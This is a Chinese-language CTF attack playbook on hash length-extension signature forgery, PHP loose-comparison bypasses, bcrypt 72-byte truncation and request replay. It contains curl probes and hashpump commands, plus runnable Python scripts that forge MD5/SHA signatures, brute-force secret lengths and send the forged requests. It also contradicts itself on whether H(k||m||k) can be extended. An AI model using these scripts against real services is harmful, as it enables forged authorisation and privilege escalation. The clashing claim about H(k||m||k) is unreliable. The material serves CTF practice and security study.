---
title: Web 侧哈希长度扩展与 MAC 误用
categories: ["web"]
topics: ["长度扩展攻击", "H(secret||msg) 误用", "签名绕过", "bcrypt 72 字节截断", "签名重放"]
signals: ["sign=", "signature=", "sig=", "hashpumpy", "$2y$", "invalid signature"]
load_when: 请求带 sign/sig/signature/checksum 且值为 32/40/64 位十六进制或 base64，源码疑似 md5(secret.data) 拼接时，加载本文做长度扩展与签名绕过。
---

# Web 侧哈希长度扩展与 MAC 误用

> **适用版本**：PHP `md5`/`sha1`/`hash()` 拼接签名（全版本）、Python `hashlib` 自研签名、Java `MessageDigest` 拼接校验；bcrypt `$2a$`/`$2b$`/`$2y$`（pyca/bcrypt 4.x）；ASP.NET/Node 的 token 自研签名
> **最后更新**：2026-12-06
> **覆盖**：Merkle–Damgård 可扩展性、`H(secret||msg)` 的 Web 写法、glue padding 在 HTTP 中怎么传、secret 长度爆破、HMAC 与 `==` 差异、bcrypt 72 字节、时间戳重放
> **边界**：哈希内部结构（压缩函数/IV/状态）的完整推导见 `knowledge/crypto-classic-hash.md`，碰撞与 `0e` magic hash 全表见 `knowledge/crypto-hash-collision.md`、`knowledge/web-php-tricks.md`；JWT 的 `kid`/`alg` 混淆见 `knowledge/web-jwt-advanced.md`，前端签名还原见 `knowledge/web-frontend-js-crypto-reverse.md`
> **参考**：见文末「参考来源」

## 识别与 Triage

**第一信号**：URL 或 body 里出现 `sign=`/`sig=`/`signature=`/`token=`/`checksum=`/`hash=`，值是 **32/40/64 位十六进制**（MD5/SHA-1/SHA-256）或 24/44 位 base64；同时**拼在 query 末尾**而不是 header。

**5 分钟命令清单**：

```bash
# 1. 判断签名到底覆盖了哪些字节：改一个字段值、不重算签名
curl -s -o /dev/null -w "%{http_code}\n" "http://TARGET/api?uid=1&role=user&sign=PASTE"
curl -s -o /dev/null -w "%{http_code}\n" "http://TARGET/api?uid=2&role=user&sign=PASTE"   # 403 -> 签名覆盖 uid

# 2. 追加一个「新参数」、签名不动：如果仍 200，说明签名只覆盖旧字段（比长度扩展更省事）
curl -s -w "\n%{http_code}\n" "http://TARGET/api?uid=1&role=user&sign=PASTE&admin=1"

# 3. 判算法：长度即算法（32=MD5/128bit，40=SHA-1，64=SHA-256，8=CRC 截断）
echo -n PASTE | grep -qiE '^[0-9a-f]{32}$' && echo MD5 || echo "not md5"

# 4. 判是不是 HMAC：把同一段明文用「几种常见拼接」本地试算，看能否复现（需已知 secret 或前端可读）
python3 - <<'PY'
import hmac, hashlib
secret = b"guess"
data = b"uid=1&role=user"
print("H(k||m)      ", hashlib.md5(secret + data).hexdigest())
print("HMAC         ", hmac.new(secret, data, hashlib.md5).hexdigest())
print("H(m||k)      ", hashlib.md5(data + secret).hexdigest())
PY

# 5. 找源码线索：签名函数名/secret 常量
curl -s http://TARGET/static/app.js | grep -oiE "(sign|md5|sha1|hmac|secret)[^;]{0,60}" | head -20
```

| 现象 | 推断 |
| --- | --- |
| 改被签名字段 → 403，追加新字段 → 200 | 签名只覆盖**白名单字段**，先试参数注入，不必做长度扩展 |
| 追加新字段 → 403，改被签名字段 → 403 | 签名覆盖整个 query 串，长度扩展候选 |
| 签名值 32 hex，且 `sign=md5(secret.queries)` 出现在源码 | 直接上 hashpump/hlextend |
| 签名值 64 hex 且每请求变化 | 大概率 `HMAC(secret, ts+nonce+params)`，去查重放而不是扩展 |
| 同一签名可重复用 10 次仍 200 | 无 nonce/无幂等校验，走重放（Step 5 之外的一条捷径） |
| `sign` 里出现 `|` 或 `.` | 多段拼接（如 `md5(a).".".md5(b)`），只需伪造其中一段 |
| 登录后存在 `$2y$10$...` 且密码长度无上限 | bcrypt 72 字节截断，注册长密码取前缀登录 |
| 参数里有 `ts=`/`expires=` 但不参与签名 | 时间戳形同虚设，改 `ts` 即可延长有效期 |

## 核心知识点

### Merkle–Damgård 为什么可扩展

MD5/SHA-1/SHA-256 都是「分组压缩 + 链式吸收」：把消息切成 512/1024 bit 块，每块与上一块的状态一起过压缩函数 `h' = f(h, block)`，最后一块尾部填入 `0x80`、若干 `0x00` 和**64/128 bit 的消息总比特长度**，输出即最终 `h`。于是给定 `H(k||m)` 与 `k||m` 的**总长度**，就能把 `pad(k||m)` 之后的任意 `m'` 继续喂给同一个压缩函数，得到 `H(k||m||pad||m')`——**不需要知道 k**。

免疫的构造：SHA-3（Keccak 海绵结构）、BLAKE2/3、任何 HMAC、任何 `H(m || k)`（secret 在后）或 `H(k || m || k)`（长度不可控）。`H(k||m||k)` 之所以免疫：追加后 pad 落在末尾 k 之前，攻击者无法让新消息末尾出现正确的 k。

### `H(secret||msg)` 在 Web 里的五种写法

| 写法 | 可扩展 | 绕过方式 |
| --- | --- | --- |
| `md5($secret . $query)` | 是 | 长度扩展，追加 `&admin=1` |
| `md5($query . $secret)` | 否 | 只能靠 secret 泄露/爆破（长度短时字典） |
| `md5($secret)` 直接当 token | 否 | 与内容无关 → 一次性拿到就永久有效，配合重放 |
| `md5($secret . $query . $secret)` | 是（前半段） | 只需知道 `secret` 长度，攻击点与第一种相同 |
| `hash_hmac('md5', $query, $secret)` | 否 | 走 key 泄露（前端硬编码）/弱 key 爆破 |

判据只有一句：**secret 是不是在最前面、且后面还拼了攻击者可控的内容**。

### glue padding 长什么样

对 `len(secret||msg) = L` 字节：

```python
L = len(secret) + len(msg)                       # L 必须已知，这是攻击唯一的未知量
zeros = (56 - (L + 1) % 64) % 64                 # 补到 56 mod 64
glue = b"\x80" + b"\x00" * zeros + struct.pack(">Q", L * 8)   # 末 8 字节 = 原始消息比特长度
new_data = msg + glue + b"&admin=1"
assert (L + len(glue)) % 64 == 0                 # 自检：glue 末端正好对齐块边界
```

`glue` 里一定有 `\x80` 和 `\x00`，所以**不能直接塞进 URL 明文**。三条落地路径：

1. **URL 百分号编码**：`\x80` → `%80`，`\x00` → `%00`。PHP `$_GET`、Python `urllib.parse.parse_qs` 都会把它还原成原始字节，服务端拿原串算签名就能对上；但有些 WAF/框架会拒绝 `%00`（需实测）。
2. **base64 一整个 data**：`data=<b64>`，服务端 `base64_decode` 后校验。最稳，只要业务支持。
3. **body 里走 multipart / form-urlencoded**：先 urlencode 再拼，注意服务端是否在签名前做了一次 decode（做了就能对上，做两次就废）。

CTF 里最常见的坑是**签名计算时机**：服务端用「原始 query string」（`$_SERVER['QUERY_STRING']`）还是「解析后的有序参数」拼接。前者可直接长度扩展；后者必须保持参数的顺序与编码形式一致，`%80%00` 会被重新编码成 `\x80\x00` 后再参与签名——两者都可能成立，**两条都试**。

### 实战：`sign = md5(secret + data)` 追加 `&admin=1`

`data=user=guest&role=user&sign=<md5>`，已知 `sign`、不知道 `secret`：

```bash
# hashpump 交互式（lucb1e/HashPump，Perl 版可直接跑）
hashpump -s 6f1ed002ab5595859014ebf0951522d9 \
         -d 'user=guest&role=user' \
         -a '&admin=1' \
         -k 16
# 输出新的 data（含 \x80 与 \x00，用 %80/%00 传送）与新的 sign
```

`-k` 是**猜测的 secret 字节数**，不知道就 1..64 枚举（见「模板 2」）。hlextend 的等价调用是 `sha.extend(append, orig_data, key_len, orig_sig)`。

### HMAC、`==` 与弱比较

- `HMAC(K,m) = H((K⊕opad) || H((K⊕ipad) || m))`——两次压缩且 K 被异或，长度扩展免疫。看到 `hash_equals`/`hmac.compare_digest` 就放弃扩展路线。
- `==` 松散比较（PHP）：`"0e12345" == "0e67890"` 为真（都当 0），于是「签名由 `0e` 开头」的 MD5 值可直接用另一个 `0e` 串通过。经典解法是暴力找一个 `md5(可控值)` 以 `0e` 开头（`240610708` → `0e462097...`），全表见 `knowledge/web-php-tricks.md`。
- `in_array($sign, $whitelist)`、`strcmp()` 返回值直接 `if (strcmp(...))`、`switch` 松散匹配都是同一族缺陷；校验必须用 `hash_equals($expect, $got)` 且比较**完整**哈希。

### bcrypt：72 字节截断与 NUL

pyca/bcrypt 的 README 明确写着「bcrypt 只处理最多 72 个字符，超出部分被忽略」。于是：

- **截断碰撞**：注册时密码 `A`（长 80 字节），登录时用 `A[:72] + "任意垃圾"` → `password_verify` 通过。
- **NUL 截断**：C 实现用 `strlen` 取长度，`"abc\0def"` 只算 `"abc"`。PHP 8 的 `password_hash` 会因含 NUL 报 `ValueError`（需实测具体版本）；老版本 `crypt()` 仍会截断。
- **`$2y$` vs `$2b$`**：PHP 生成的 `$2y$` 与 OpenBSD 的 `$2b$` 在实现上有细微差别（历史上 `$2a$` 有个 bug），跨语言校验失败时先对齐前缀。
- 正确的口令哈希应换 Argon2id/PBKDF2（RFC 8018），bcrypt 已不适合长口令场景。

### 时间戳签名与重放

签名里带 `ts`/`nonce` 只有**服务端也校验**才有意义。三类常见失效：

1. `ts` 参与了签名，但服务端只检查「签名正确」，从不判断 `now - ts < 300`。→ 把旧请求原样重放即可。
2. 判断写成 `ts < now - 300`（漏了 `now - ts` 的下界）或 `abs()` 写成有符号比较，未来时间戳反而放行。→ 把 `ts` 改成未来 10 年，签名重算或重放。
3. `nonce` 只在前端生成、服务端只存内存且重启即清空，或 key 是 `nonce` 而非「用户+nonce」→ 跨用户复用同一 nonce 的签名。

## 攻击链与解题流程

### Step 1 圈定签名覆盖范围
**目的**：确认是「白名单字段签名」「整串签名」还是「仅用户名签名」。
**命令**：固定 `sign`，逐个改一个字段（`uid`/`role`/`amount`/`ts`），再单独追加一个新字段，记录 4 组状态码；把结果整理成「字段 × 是否被签名」的矩阵。
**失败分支**：所有改动都 403 且追加也 403 → 整串签名，进 Step 2。改成 200 但业务无变化 → 该字段根本不参与鉴权，换字段试。

### Step 2 判定算法与 secret 长度
**目的**：得到 `(算法, L)` 两个输入，长度扩展只需这两样。
**命令**：按值长度猜算法（32→MD5，40→SHA-1，64→SHA-256）；然后跑「模板 2」对 `L=1..64` 生成候选并逐个打点。
**失败分支**：64 组全失败 → ① 是 HMAC；② secret 在**后面**；③ 服务端用了解析后的参数拼接（glue 被规整掉）。改用「改编码形式但保持语义」的探针（`&role=user` 换成 `&role=user%00`）确认服务端是否对原串签名。

### Step 3 生成扩展后的 data
**目的**：拿到 `new_data`（含二进制 glue）与 `new_sign`。
**命令**：`hashpump -s <sign> -d <orig_data> -a '&admin=1' -k <L>`；或 `python3 -c "import hlextend; ..."`。
**失败分支**：工具报 `length is not a multiple` → `-d` 里的 data 必须与真实参与签名的字节**完全一致**（少一个 `&`、多一个空格都失败）；签名值是 hex 还是 base64 要对上（`-s` 只吃 hex，base64 先转）。

### Step 4 编码适配
**目的**：让 glue 里的 `\x80`/`\x00` 原封不动到达服务端。
**命令**：`python3 -c "import urllib.parse,sys;print(urllib.parse.quote(sys.stdin.buffer.read()))"`（用 `quote` 不用 `quote_plus`，后者把 `%00` 之外的空格变 `+`）；或整体 base64。
**失败分支**：`%00` 被 400 → 换 body 传；仍 400 说明 WAF 拦 NUL 字节，改用 base64 或找另一个「data 从 body 读」的接口。

### Step 5 落地与提权
**目的**：把「签名合法」转成实际影响。
**命令**：发送扩展后的请求，比对响应里的 `role`/`admin`/金额/下载链接；保存「原请求 vs 扩展请求」两份响应。
**失败分支**：签名过了但参数被覆盖 → 服务端把 `admin=1` 当未知字段丢弃；改用 `uid=1&uid=2` 重复参数或数组 `uid[]=`。业务层还校验 `uid` 与 session 一致 → 长度扩展只能改已签名字段之外的东西，转越权（`knowledge/web-idor-mass-assignment.md`）。

### Step 6 走不通时换面
**目的**：及时止损，避免在 HMAC 上耗时间。
**命令**：检查「同签名重复请求 N 次」是否都 200（重放）；检查 `sign` 是否只覆盖 `uid` 而不覆盖 `role`（参数注入）；检查前端是否硬编码 secret（`knowledge/web-frontend-js-crypto-reverse.md`）。
**失败分支**：三条都否定 → 签名体系较健壮，把注意力转到业务逻辑或 IDOR，不要继续爆破 secret。

## 常见变体与绕过

| 变体 | 触发条件 | 要点 |
| --- | --- | --- |
| 白名单字段签名 | 只签 `uid`+`ts` | 追加 `&admin=1` 直接生效，无需扩展 |
| 签名覆盖原始 query 串 | `$_SERVER['QUERY_STRING']` 参与拼接 | 长度扩展主战场；注意编码形式要还原一致 |
| 签名覆盖排序后参数 | `ksort()` + `http_build_query()` | glue 会被重新编码，扩展基本失效；转参数注入 |
| 双重 MD5 截断 | `substr(md5(s), 0, 16)` | 截断不改可扩展性，但碰撞面变大，可试碰撞 |
| base64 传输 data | `data=<b64>` | 最友好的落地路径，glue 原样保留 |
| secret 在后 `H(m‖k)` | `md5($data.$secret)` | 不可扩展；若 secret 短（≤6 字节）可字典爆破 |
| `H(k‖m‖k)` | 双向拼接 | 免疫扩展，但若 `m` 可控且 k 相同，可做「固定点」式碰撞（罕见） |
| CRC32/HMAC 混用 | 校验和用 CRC32 | CRC32 无密钥，直接本地重算，连扩展都不需要 |
| 时间戳不校验 | `ts` 参与签名但无窗口检查 | 旧请求无限重放；优先于任何密码学攻击 |
| bcrypt 长口令 | 注册接口无长度上限 | `A[:72]+任意` 登录成功；也可反过来用 72 字节前缀撞库 |

## 工具与脚本模板

### 依赖与版本

| 工具 | 用途 | 版本/备注 |
| --- | --- | --- |
| hlextend | Python 长度扩展（推荐） | `pip install hlextend`；`sha.extend(append, orig, klen, sig)` |
| hashpumpy | Python 版 hashpump 绑定 | PyPI 1.2，`hashpumpy.hashpump(sig, data, append, klen)` |
| HashPump | 原版 Perl/C CLI | `lucb1e/HashPump`（`bwall` 原仓库已 404）；`-s -d -a -k` |
| requests | 打点与二值判定 | 2.31+ |
| php-cli | 复现 PHP 侧拼接/松散比较 | `php -r`，注意 PHP 8 的 NUL 行为 |
| bcrypt(pyca) | 验证 72 字节截断 | 4.x，`bcrypt.hashpw/checkpw` |

### 模板 1：hlextend 全流程（生成 + 发送）

```python
#!/usr/bin/env python3
"""lenext.py —— 长度扩展 + HTTP 落地
用法: python3 lenext.py <url> <orig_data> <orig_sig_hex> <key_len> <append> [--b64]
"""
import sys, requests, hlextend

url, data, sig, klen, append = sys.argv[1], sys.argv[2].encode(), sys.argv[3], int(sys.argv[4]), sys.argv[5]
use_b64 = "--b64" in sys.argv

sha = hlextend.new("sha256") if len(sig) == 64 else hlextend.new("md5")
new_data, new_sig = sha.extend(append.encode(), data, klen, sig)

print("[*] new_data(hex):", new_data.hex())
print("[*] new_sig:", new_sig)
assert sha.hexdigest() == new_sig, "自检失败：hlextend 状态与签名不一致"

if use_b64:
    import base64
    params = {"data": base64.b64encode(new_data).decode(), "sign": new_sig}
else:
    params = {"data": new_data.decode("latin-1"), "sign": new_sig}   # 让 requests 自行百分号编码

r = requests.get(url, params=params, timeout=10)
print("[+]", r.status_code, r.text[:400])
if r.status_code == 403:
    print("[-] 403：secret 长度猜错 / 服务端用解析后参数签名 / 其实是 HMAC")
```

### 模板 2：secret 长度爆破（二值判定）

```python
#!/usr/bin/env python3
"""brute_klen.py —— 枚举 secret 字节数
用法: python3 brute_klen.py <url> <orig_data> <orig_sig_hex> [max_klen]
"""
import sys, requests, hlextend

url, data, sig = sys.argv[1], sys.argv[2].encode(), sys.argv[3]
max_k = int(sys.argv[4]) if len(sys.argv) > 4 else 64
alg = {32: "md5", 40: "sha1", 64: "sha256"}[len(sig)]

def hit(k: int) -> bool:
    sha = hlextend.new(alg)
    nd, ns = sha.extend(b"&admin=1", data, k, sig)
    r = requests.get(url, params={"data": nd.decode("latin-1"), "sign": ns}, timeout=8)
    if r.status_code == 200 and "error" not in r.text.lower():
        print(f"[+] klen={k} 命中: {r.text[:200]}")
        return True
    return False

for k in range(1, max_k + 1):
    if hit(k):
        break
else:
    print("[-] 1..%d 全失败：改判是否为 HMAC / 参数是否被重编码" % max_k)
```

### 模板 3：bcrypt 72 字节与 PHP 松散比较验证

```python
#!/usr/bin/env python3
"""mac_misuse_probe.py —— 两个最常见的 MAC/口令误用，本地先验证再打点"""
import bcrypt, hashlib, itertools

# 1) bcrypt 72 字节截断：注册用了 80 字节密码，用 72 字节前缀即可登录
pw = b"A" * 80
h = bcrypt.hashpw(pw, bcrypt.gensalt(rounds=4))
print("72 前缀登录:", bcrypt.checkpw(b"A" * 72 + b"whatever", h))   # True
print("另一 72 前缀:", bcrypt.checkpw(b"A" * 72 + b"ZZZ", h))        # True

# 2) PHP 松散比较：找一个 md5 以 0e 开头的值（等价于 PHP 的 "0e123" == "0e456"）
for i in itertools.count():
    s = str(i)
    if hashlib.md5(s.encode()).hexdigest().startswith("0e"):
        print("magic:", s, hashlib.md5(s.encode()).hexdigest())
        break
# PHP 侧验证: php -r 'var_dump("0e1" == "0e2", md5("240610708") == "0e462097431906509019562988736854");'
```

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
| --- | --- | --- |
| secret 长度猜错 | `-k` 差 1 字节，签名永远对不上 | 模板 2 枚举 1..64；命中后把 `k` 写死重跑一次确认可复现 |
| 原 data 少了一个 `&` | 工具算出的签名基准错 | 打印 `data.hex()`，与抓包原文逐字节 diff |
| 签名值 base64 当 hex 传 | hashpump 报长度错误 | `base64 -d` 后 `xxd -p` 转 hex 再用 |
| `%00` 被拒 | 400/403 但签名逻辑没错 | 改 base64 body 传输；或换一个不校验 NUL 的接口 |
| 服务端对参数重排序 | glue 被 `http_build_query` 重编码 | 用「只在尾部追加」的接口（一次性拼接的 query），或改走 header 里的 `X-Sig` |
| 把 HMAC 当拼接签名 | 1..64 全不命中 | 本地 `hmac.new` 与 `h(k+m)` 各算一遍对比服务端值（需已知 key） |
| 查到 `bwall/HashPump` 404 就放弃 | 找不到工具 | 用 `lucb1e/HashPump` 或 `pip install hashpumpy`/`hlextend` |
| 以为 SHA-3 也能扩展 | 攻击全失败 | 输出长度 32 但算法是 SHA3-256 时，扩展必失败；换签名实现 |
| bcrypt 截断没验到 | 注册 80 字节密码但仍登录失败 | 先本地 `checkpw(A*72+junk, hash)` 确认库行为，再打远端 |
| `0e` 比较需要两边都纯数字 | PHP 8 下 `"0e1" == "abc"` 为 false | PHP 7/8 行为不同，`php -r` 实测；PHP 8 已修 `0e` 数组/数字字符串比较 |

## 进阶方向

- **自动化签名类型识别**：写一个「拼接形式枚举器」，对 `k+m` / `m+k` / `k+m+k` / `hmac` 四种构造 × 未知 k 长度做并发探测，用响应码 + 响应体指纹聚类，几十个请求就能定性。
- **碰撞替代扩展**：MD5/SHA-1 已被破，遇到「校验文件哈希」类业务（上传/补丁/缓存键）优先做 collision 攻击而非扩展，见 `knowledge/crypto-hash-collision.md`。
- **从扩展走向注入**：能通过签名校验后，「追加 `&admin=1`」在 PHP 里等价于追加一个新 GET 参数；在 Java Spring 里则可能触发 `uid=1&uid=2` 取第一个/最后一个的差异——把「签名绕过」当入口，把「参数解析差异」当利用。
- **协议级重放**：把请求抓到后丢进 `ffuf -request`/`nuclei` 的 raw request 模式批量重放，配合 `X-Forwarded-For` 换源、`If-None-Match` 变体，验证「签名有效期」是否真的存在。
- **口令哈希的正确姿势**：审计时检查是否用了 Argon2id/scrypt/PBKDF2（RFC 8018）以及参数（memory/iterations），bcrypt cost<10 视为弱；同时检查注册接口是否限制密码长度（>72 字节应拒绝而非静默截断）。

## 参考来源

1. RFC 2104（HMAC：Keyed-Hashing for Message Authentication，含 `H(k||m)` 与 HMAC 的差别） — https://www.rfc-editor.org/rfc/rfc2104（访问于 2026-12-06）
2. RFC 8018（PKCS #5 v2.1：PBKDF2 等口令哈希规范） — https://www.rfc-editor.org/rfc/rfc8018（访问于 2026-12-06）
3. hlextend（Python 长度扩展库，`extend(append, orig, klen, sig)` 用法） — https://github.com/stephenbradshaw/hlextend（访问于 2026-12-06）
4. HashPump（可用的 fork，CLI `-s -d -a -k`） — https://github.com/lucb1e/HashPump（访问于 2026-12-06）
5. hashpumpy（PyPI 1.2，hashpump 的 Python 绑定） — https://pypi.org/project/hashpumpy/（访问于 2026-12-06）
6. pyca/bcrypt README（「bcrypt 只处理最多 72 个字符，超出部分被忽略」） — https://github.com/pyca/bcrypt/（访问于 2026-12-06）
7. PHP Manual：Comparison Operators（`==` 的松散比较规则与类型 juggling） — https://www.php.net/manual/en/language.operators.comparison.php（访问于 2026-12-06）
8. Length extension attack（Merkle–Damgård 可扩展性的结构说明） — https://en.wikipedia.org/wiki/Length_extension_attack（访问于 2026-12-06）
